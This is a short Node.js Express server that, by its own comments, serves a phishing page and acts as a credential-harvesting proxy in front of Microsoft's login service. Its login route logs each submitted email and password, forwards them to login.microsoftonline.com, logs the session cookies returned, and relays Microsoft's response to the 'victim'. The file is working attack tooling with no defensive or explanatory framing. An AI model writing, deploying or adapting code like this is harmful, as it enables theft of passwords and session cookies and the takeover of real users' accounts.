const express = require('express');
const path = require('path');
const axios = require('axios');
const querystring = require('querystring');

const app = express();
const PORT = process.env.PORT || 3000;

app.use(express.urlencoded({ extended: true }));
app.use(express.json());

// Log everything to the console (Render will show this)
app.use((req, res, next) => {
  console.log(`📡 ${req.method} ${req.url}`);
  next();
});

// Serve your phishing page and other files
app.use(express.static('./'));

// Catch weird service worker requests (just say OK)
app.get(/^\/[a-zA-Z0-9]{10,}$/, (req, res) => res.sendStatus(200));

// The magic route – captures credentials
app.post('/api/auth/login', async (req, res) => {
  const email = req.body.email || '';
  const password = req.body.password || '';
  console.log(`🔐 CREDENTIALS CAPTURED: ${email} | ${password}`);

  // Forward to Microsoft to get cookies
  try {
    const response = await axios({
      method: 'POST',
      url: 'https://login.microsoftonline.com/common/login',
      headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
      data: querystring.stringify({ login: email, passwd: password, loginMethod: 'Password' }),
      maxRedirects: 0,
      validateStatus: status => status >= 200 && status < 400,
      responseType: 'arraybuffer'
    });

    const cookies = response.headers['set-cookie'];
    if (cookies) {
      console.log(`🍪 COOKIES FROM MICROSOFT:`);
      cookies.forEach(c => console.log(`   ${c}`));
    }

    // Forward the response to the victim
    res.status(response.status);
    for (const [key, value] of Object.entries(response.headers)) {
      if (key !== 'content-encoding' && key !== 'transfer-encoding') {
        res.setHeader(key, value);
      }
    }
    res.send(response.data);
  } catch (error) {
    if (error.response) {
      const cookies = error.response.headers['set-cookie'];
      if (cookies) {
        console.log(`🍪 COOKIES (from error):`);
        cookies.forEach(c => console.log(`   ${c}`));
      }
      res.status(error.response.status);
      for (const [key, value] of Object.entries(error.response.headers)) {
        if (key !== 'content-encoding' && key !== 'transfer-encoding') {
          res.setHeader(key, value);
        }
      }
      res.send(error.response.data);
    } else {
      res.redirect('https://login.microsoftonline.com');
    }
  }
});

// 404 fallback
app.use((req, res) => {
  res.status(404).send('Page not found (but that\'s okay)');
});

app.listen(PORT, '0.0.0.0', () => {
  console.log(`✅ Proxy running on port ${PORT}`);
});